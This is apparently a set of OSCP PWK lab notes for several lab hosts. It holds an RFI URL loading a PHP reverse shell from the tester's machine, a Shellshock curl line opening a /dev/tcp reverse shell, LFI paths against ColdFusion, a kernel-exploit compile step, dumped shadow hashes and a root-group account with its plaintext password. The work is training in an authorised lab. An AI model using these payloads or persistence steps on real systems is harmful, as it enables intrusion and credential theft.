# OSCP PWK Labs - pages 61-90 (10.11.1.7)

> Split from `A2.PWKLabs.pdf`
> Category: `labs`
> Pages: 61-90

## Page 61

3.  How many static pages are being assessed? (approximate)
  4.  How many dynamic pages are being assessed? (approximate)
  5.  Will the source code be made readily available?
  6.  Will there be any kind of documentation?
       1. If yes, what kind of documentation?
  7. Will static analysis be performed on this application?
  8. Does the client want fuzzing performed against this application?
  9. Does the client want role-based testing performed against this application?
  10. Does the client want credentialed scans of web applications performed?


https://blog.pentesterlab.com/scoping-f3547525f9df

http://www.pentest-standard.org/index.php/Pre-engagement




10.11.1.7
Tuesday, August 29, 2017
7:56 PM


nmap 10.11.1.7 --script=rdp-vuln-ms12-020.nse


//

starting Nmap 7.50 ( https://nmap.org ) at 2017-08-29 14:44 EDT
Stats: 0:00:02 elapsed; 0 hosts completed (1 up), 1 undergoing SYN
Stealth Scan
SYN Stealth Scan Timing: About 0.65% done
Nmap scan report for 10.11.1.7
Host is up (0.12s latency).
Not shown: 999 filtered ports
PORT STATE SERVICE
3389/tcp open ms-wbt-server
| rdp-vuln-ms12-020:
| VULNERABLE:
| MS12-020 Remote Desktop Protocol Denial Of Service
Vulnerability
| State: VULNERABLE

## Page 62

| IDs: CVE:CVE-2012-0152
| Risk factor: Medium CVSSv2: 4.3 (MEDIUM)
(AV:N/AC:M/Au:N/C:N/I:N/A:P)
|      Remote Desktop Protocol vulnerability that could allow
remote attackers to cause a denial of service.
|
| Disclosure date: 2012-03-13
| References:
|    https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2012-
0152
|    http://technet.microsoft.com/en-us/security/bulletin/ms12-
020
|
| MS12-020 Remote Desktop Protocol Remote Code Execution
Vulnerability
| State: VULNERABLE
| IDs: CVE:CVE-2012-0002
| Risk factor: High CVSSv2: 9.3 (HIGH)
(AV:N/AC:M/Au:N/C:C/I:C/A:C)
|      Remote Desktop Protocol vulnerability that could allow
remote attackers to execute arbitrary code on the targeted system.
|
| Disclosure date: 2012-03-13
| References:
|    http://technet.microsoft.com/en-us/security/bulletin/ms12-
020
|_ https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2012-
0002
MAC Address: 00:50:56:B8:7F:98 (VMware)

 2. The results of all TCP ports returned nothing :

root@kali:~/OBSERVER# nmap -p- 10.11.1.7 -T4 -vv

Starting Nmap 7.50 ( https://nmap.org ) at 2017-08-29 13:48 EDT

## Page 63

Initiating ARP Ping Scan at 13:48
Scanning 10.11.1.7 [1 port]
Completed ARP Ping Scan at 13:48, 0.22s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 13:48
Completed Parallel DNS resolution of 1 host. at 13:48, 0.04s elapsed
Initiating SYN Stealth Scan at 13:48
Scanning 10.11.1.7 [65535 ports]
Discovered open port 3389/tcp on 10.11.1.7
SYN Stealth Scan Timing: About 5.93% done; ETC: 13:57 (0:08:11
remaining)
Stats: 0:17:52 elapsed; 0 hosts completed (1 up), 1 undergoing SYN
Stealth Scan
SYN Stealth Scan Timing: About 45.75% done; ETC: 14:27 (0:21:11
remaining)
Stats: 0:17:53 elapsed; 0 hosts completed (1 up), 1 undergoing SYN
Stealth Scan
SYN Stealth Scan Timing: About 45.79% done; ETC: 14:27 (0:21:10
remaining)
SYN Stealth Scan Timing: About 54.97% done; ETC: 14:31 (0:19:12
remaining)

Nmap scan report for 10.11.1.7
Host is up, received arp-response (0.11s latency).
Scanned at 2017-08-29 13:48:34 EDT for 3089s
Not shown: 65534 filtered ports
Reason: 65534 no-responses
PORT STATE SERVICE          REASON
3389/tcp open ms-wbt-server syn-ack ttl 128
MAC Address: 00:50:56:B8:7F:98 (VMware)

Read data files from: /usr/bin/../share/nmap
Nmap done: 1 IP address (1 host up) scanned in 3089.18 seconds
     Raw packets sent: 133299 (5.865MB) | Rcvd: 2232 (98.108KB)

## Page 64

The machine is vulnerable to CVE-2012-0002. which is a windows
DOS attack.


//connected to the RDP
rdesktop 10.11.1.7

It showed to be a window XP machine but the NMAP OS print failed
to pick that up .

So the vulvierlity just crashes it no good


Port knocking ?

So only port 3389 is open.. So try to listen on that port .. Try to vn on that port .

Open wireshark and also arp scanner at the same time


Look at wireshark! Related to 10.11.1.229


306      Vmware_b8:7f:98        235.102430       Broadcast      ARP      60     Who has 10.11.1.229?
Tell 10.11.1.7




10.11.1.8
Sunday, September 3, 2017
2:22 PM


      So a basic NMAP was run :

## Page 65

We used service 80 to exploit :




Running Dirb


Running gobuster :

## Page 66

we didn't get much so we ran it again using the CGI wordlist


root@kali:~# gobuster -u http://10.11.1.71/ \
 -w /usr/share/seclists/Discovery/Web_Content/cgis.txt \
 -s '200,204,301,302,307,403,500' -e

## Page 67

//if not .CGI then you cannot use shellshock coz try to find a cgi-
  bin /admin if they are not usable then nothing you can do .

  Summary :

   We know
1. Web Application -
2. Web Technologies - PHP 5.5.9
3. Web Server - Apache httpd 2.0.52 (centos
4. SSH Service - OpenSSH 3.9
5. Database - MySQL (Not sure on the version)
6. OS -Centos or linux 2.6..28

  CUPS is not vulnerable to remote exploation you
  need to use it locally for privilege escalation.

  The 0x00strnig that is on the desktop/CPUs-remote.py is for
  local escaltion
  we currently need to find a remote exploit .

  NON worked for some reason I got a no route found, even my
  configuration was correct and the port was open on the target.

## Page 68

Tested the http://10.11.1.8/internal and looked at the source
code and I found that it is using /advanced_comment_system/

A bit of research and googling I found the ACS_path exploit (
http://www.securityfocus.com/bid/42964/exploit )

## Page 69

http://www.securityfocus.com/bid/42964/exploit

The exploit explained how to use it :

## Page 70

http://www.example.com/path/advanced_comment_system/in
dex.php?ACS_path=[shell.txt?]
http://www.example.com//advanced_comment_system/admin.
php?ACS_path=[shell.txt?]
http://www.securityfocus.com/bid/42964/exploit


So I used the above, this cane be seen below

http://10.11.1.8/internal/advanced_comment_system/index.ph
p?ACS_path=/etc/passwd%00

//example of the passwd file

     <div id="ACS_Comments_Container">
     root:x:0:0:root:/root:/bin/bash
     bin:x:1:1:bin:/bin:/sbin/nologin
     daemon:x:2:2:daemon:/sbin:/sbin/nologin
     adm:x:3:4:adm:/var/adm:/sbin/nologin
     lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
     sync:x:5:0:sync:/sbin:/bin/sync
     shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
     halt:x:7:0:halt:/sbin:/sbin/halt
     mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
     news:x:9:13:news:/etc/news:/sbin/nologin
     uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
     operator:x:11:0:operator:/root:/sbin/nologin
     games:x:12:100:games:/usr/games:/sbin/nologin
     gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
     ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
     nobody:x:99:99:Nobody:/:/sbin/nologin
     dbus:x:81:81:System message bus:/:/sbin/nologin
     vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
     rpm:x:37:37::/var/lib/rpm:/sbin/nologin
     haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
     netdump:x:34:34:Network Crash Dump user:/var/crash:/bin/bash
     nscd:x:28:28:NSCD Daemon:/:/sbin/nologin
     sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
     rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
     mailnull:x:47:47::/var/spool/mqueue:/sbin/nologin
     smmsp:x:51:51::/var/spool/mqueue:/sbin/nologin
     rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
     nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
     pcap:x:77:77::/var/arpwatch:/sbin/nologin
     apache:x:48:48:Apache:/var/www:/sbin/nologin
     squid:x:23:23::/var/spool/squid:/sbin/nologin
     webalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologin

## Page 71

xfs:x:43:43:X Font Server:/etc/X11/fs:/sbin/nologin
     ntp:x:38:38::/etc/ntp:/sbin/nologin
     mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
     root:x:0:0:root:/root:/bin/bash
     bin:x:1:1:bin:/bin:/sbin/nologin
     daemon:x:2:2:daemon:/sbin:/sbin/nologin
     adm:x:3:4:adm:/var/adm:/sbin/nologin
     lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
     sync:x:5:0:sync:/sbin:/bin/sync
     shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
     halt:x:7:0:halt:/sbin:/sbin/halt
     mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
     news:x:9:13:news:/etc/news:/sbin/nologin
     uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
     operator:x:11:0:operator:/root:/sbin/nologin
     games:x:12:100:games:/usr/games:/sbin/nologin
     gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
     ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
     nobody:x:99:99:Nobody:/:/sbin/nologin
     dbus:x:81:81:System message bus:/:/sbin/nologin
     vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
     rpm:x:37:37::/var/lib/rpm:/sbin/nologin
     haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
     netdump:x:34:34:Network Crash Dump user:/var/crash:/bin/bash
     nscd:x:28:28:NSCD Daemon:/:/sbin/nologin
     sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
     rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
     mailnull:x:47:47::/var/spool/mqueue:/sbin/nologin
     smmsp:x:51:51::/var/spool/mqueue:/sbin/nologin
     rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
     nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
     pcap:x:77:77::/var/arpwatch:/sbin/nologin
     apache:x:48:48:Apache:/var/www:/sbin/nologin
     squid:x:23:23::/var/spool/squid:/sbin/nologin
     webalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologin
     xfs:x:43:43:X Font Server:/etc/X11/fs:/sbin/nologin
     ntp:x:38:38::/etc/ntp:/sbin/nologin
     mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
      <h1></h1>
        <div id="ACS_Comments" style="display:none;">
        </div>
      <div id="ACS_Comment_LeaveAComment">
        <h1></h1>

After looking at the source code for the http://10.11.1.8/internal
, I discovered the ACS vulnerability and so I have created a
reverse-shell.php to be called .

http://10.11.1.8/internal/advanced_comment_system/index.php?ACS_path=http://10.11.0.7
1/php-reverse-shell.php?

## Page 72

This worked after I disabled PHP on my machine due to the
reverse shell being ran by me instead of being passed as text to
the victim,

       sudo a2dismod php5

Managed to get a reverse shell




I need to read the RFI remote reverse shell

I have tried to use dirty cow as it is on 2.6 version however I
could not ./ execute anything and also gcc is not installed on
that machine , look at other options such as Linux version . The
current Linux version 2.6.9-90.EL i686. Using the exploit 9545,
which was compiled on my machine was used , the file was
complied using the flags for based 32, the file was transferred
from my machine to the victim.

gcc -m32 -Wl,--hash-style=both -o 9545_new 9545.c

## Page 73

Trying dirty cow as well.

## Page 74

So I managed to get over that by the permission by changing the
permission by "chmod 777" and then retried the exploit,
however using the "python -c 'import pty;pty.spawn("/bin/bash")' "
gave me a real shell. This is due to getting failed tty why and other
issues with the current reverse shell bash provided.
And got the proof.txt and also created an account for just fun times
:)

## Page 75

The shadow file:

cat /etc/shadow
root:$1$2xFdVkZ.$qezz2fIJmpMkAX8QaNt/h/:16902:0:99999:7:::

## Page 76

bin:*:14503:0:99999:7:::
daemon:*:14503:0:99999:7:::
adm:*:14503:0:99999:7:::
lp:*:14503:0:99999:7:::
sync:*:14503:0:99999:7:::
shutdown:*:14503:0:99999:7:::
halt:*:14503:0:99999:7:::
mail:*:14503:0:99999:7:::
news:*:14503:0:99999:7:::
uucp:*:14503:0:99999:7:::
operator:*:14503:0:99999:7:::
games:*:14503:0:99999:7:::
gopher:*:14503:0:99999:7:::
ftp:*:14503:0:99999:7:::
nobody:*:14503:0:99999:7:::
dbus:!!:14503:0:99999:7:::
vcsa:!!:14503:0:99999:7:::
rpm:!!:14503:0:99999:7:::
haldaemon:!!:14503:0:99999:7:::
netdump:!!:14503:0:99999:7:::
nscd:!!:14503:0:99999:7:::
sshd:!!:14503:0:99999:7:::
rpc:!!:14503:0:99999:7:::
mailnull:!!:14503:0:99999:7:::
smmsp:!!:14503:0:99999:7:::
rpcuser:!!:14503:0:99999:7:::
nfsnobody:!!:14503:0:99999:7:::
pcap:!!:14503:0:99999:7:::
apache:!!:14503:0:99999:7:::
squid:!!:14503:0:99999:7:::
webalizer:!!:14503:0:99999:7:::
xfs:!!:14503:0:99999:7:::
ntp:!!:14503:0:99999:7:::
mysql:!!:14503::::::
behnam:$1$.VIXsMgw$rnXv7huztxowboLYdmw8n/:17415:0:99999:7:::
sh-3.00#
*******Passwd*************
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
news:x:9:13:news:/etc/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
games:x:12:100:games:/usr/games:/sbin/nologin

## Page 77

gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
nobody:x:99:99:Nobody:/:/sbin/nologin
dbus:x:81:81:System message bus:/:/sbin/nologin
vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
rpm:x:37:37::/var/lib/rpm:/sbin/nologin
haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
netdump:x:34:34:Network Crash Dump user:/var/crash:/bin/bash
nscd:x:28:28:NSCD Daemon:/:/sbin/nologin
sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
mailnull:x:47:47::/var/spool/mqueue:/sbin/nologin
smmsp:x:51:51::/var/spool/mqueue:/sbin/nologin
rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
pcap:x:77:77::/var/arpwatch:/sbin/nologin
apache:x:48:48:Apache:/var/www:/sbin/nologin
squid:x:23:23::/var/spool/squid:/sbin/nologin
webalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologin
xfs:x:43:43:X Font Server:/etc/X11/fs:/sbin/nologin
ntp:x:38:38::/etc/ntp:/sbin/nologin
mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
behnam:x:500:500::/home/behnam:/bin/bash
sh-3.00#

## Page 78

curl -A "() { ignored; }; echo Content-Type: text/plain ; echo ; echo ;
/bin/bash -i >& /dev/tcp/<attacker_ip>/443 0>&1"
http://<victim_ip/cgi-bin/vulnerable.cgi
sh-3.00# cat proof.txt
cat proof.txt
f56a325ef00d4553a4046b7eacc5d667
sh-3.00# md5sum proof.txt
md5sum proof.txt
f368425f66c84f837c584527a9b05219 proof.txt
sh-3.00#

Created an account on ssh

root@kali:/var/www/html/dirty# ssh iran@10.11.1.8
iran@10.11.1.8's password:
[iran@phoenix ~]$ id
uid=502(iran) gid=502(iran) groups=0(root),502(iran)
[iran@phoenix ~]$ ls
[iran@phoenix ~]$ cd /root
[iran@phoenix root]$ ls
anaconda-ks.cfg install.log install.log.syslog mbox  proof.txt
[iran@phoenix root]$
[iran@phoenix root]$




[root@phoenix ..]# useradd -G root behnam
 useradd -G root behnam
useradd: user behnam exists
[root@phoenix ..]# groupadd root
groupadd root
groupadd: group root exists
[root@phoenix ..]# useradd -G root behnma
useradd -G root behnma
[root@phoenix ..]#

[root@phoenix ..]# useradd -G root iran
useradd -G root iran
[root@phoenix ..]# passwd iran
passwd iran
Changing password for user iran.
New UNIX password: iranianking@/

Retype new UNIX password: iranianking@/

passwd: all authentication tokens updated successfully.
[root@phoenix ..]#

## Page 79

To




10.11.1.5
Thursday, August 24, 2017
10:35 PM


Enumerated the ports

I use the port 135


root@kali:/usr/share/nmap/scripts# nmap 10.11.1.5 -p 139 --script=broadcast-netbios-master-
browser.nse

Starting Nmap 7.50 ( https://nmap.org ) at 2017-08-24 16:43 EDT
Pre-scan script results:
| broadcast-netbios-master-browser:
|_ip server domain
Nmap scan report for 10.11.1.5
Host is up (0.11s latency).

PORT STATE SERVICE
139/tcp open netbios-ssn
MAC Address: 00:50:56:B8:2F:F5 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 5.85 seconds
root@kali:/usr/share/nmap/scripts#


The exploit used as it has a netbios on window xp machine

Meta sploit explolit ms03_026_dcom




Cracking the password for alice is : aliceishere

## Page 80

Flag: ed20b785808f615be2c588ed925b18ce




10.11.1.10
Thursday, September 21, 2017
7:38 PM


The enumeration of the host showed only port 80 being open running
windows 2003 with IIS :

IP :10.11.1.10

## Page 81

80/tcp open http syn-ack ttl 128 Microsoft IIS httpd 6.0



set is up (0.10s latency).
Not shown: 999 filtered ports
PORT STATE SERVICE VERSION
80/tcp open http Microsoft IIS httpd 6.0
| http-methods:
|_ Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/6.0
|_http-title: Under Construction
MAC Address: 00:50:56:B8:EF:2F (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed
port
Device type: general purpose|WAP
Running (JUST GUESSING): Microsoft Windows 2003|XP|2000 (89%), Apple embedded (86%)
OS CPE: cpe:/o:microsoft:windows_server_2003::sp2 cpe:/o:microsoft:windows_xp::sp3
cpe:/o:microsoft:windows_2000::sp4 cpe:/h:apple:airport_extreme
Aggressive OS guesses: Microsoft Windows Server 2003 SP2 (89%), Microsoft Windows XP SP3
(89%), Microsoft Windows 2000 SP4 (87%), Apple AirPort Extreme WAP (86%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

TRACEROUTE
HOP RTT   ADDRESS
1 101.24 ms 10.11.1.10


The interesting site was http://10.11.1.10/CFIDE/administrator/enter.cfm which was discovered by
the results of dirb:

## Page 82

Accessing the Adobe coldfusion 8 login page displayed a login page:
After some research discovered the site is vulnerable to LFI attack,

The below link provided the default password which was encrypted by sha1 :


AAFDC23870ECBCD3D557B6423A8982134E17927E

Which decodes to : pass123


http://10.11.1.10/CFIDE/administrator/enter.cfm?locale=../../../../../../../../../../ColdFusion8\logs\ap
plication.log%00en

## Page 83

I could of attempted to use FCKeditor as it is vulnerable to it as it run :

Verion 2.4.2 build 14978

Exploit : https://www.exploit-db.com/exploits/15484/




//Denied access when you try to upload a script to the upload directory

## Page 84

After logging to the adobe control panel change the security password to "no authentication " . I
needed some sort of OS access so I have used "cfexec.cfm" script.

I have used the scheduled tasks to create a task and get the "Cfexec.cfm" from my apache webserver
and store it in the "wwwroot\CFIDE" directory . I did try the "wwwroot" however it failed to upload, I
guess due to permission but I discovered the CDIFE as I was in it and also from checking the
directories

## Page 85

//created schedule which was ran between the time of 9:00 am - 9:22 every 1:01 minute.
The system time was found by looking at the logs.

It would pull "cfexec.cfm" and save it to the wwwroot folder location

## Page 86

After the scheduled has ran I managed to access the CMD and capture the proof text
The script uploaded to : 10.11.1.10/CFIDE/cfexec.cfm
file was saved : c:\intepub\wwwroot\CFIDE\cfexec.cfm

Directory : Using "c:\Documents and settings\administrator\desktop\"
Will help with a space is not good for it.

## Page 87

// The flag = proof.txt

## Page 88

// Administrator rights

## Page 89

Gateway = 10.11.1.220



//hostname

## Page 90

//system info
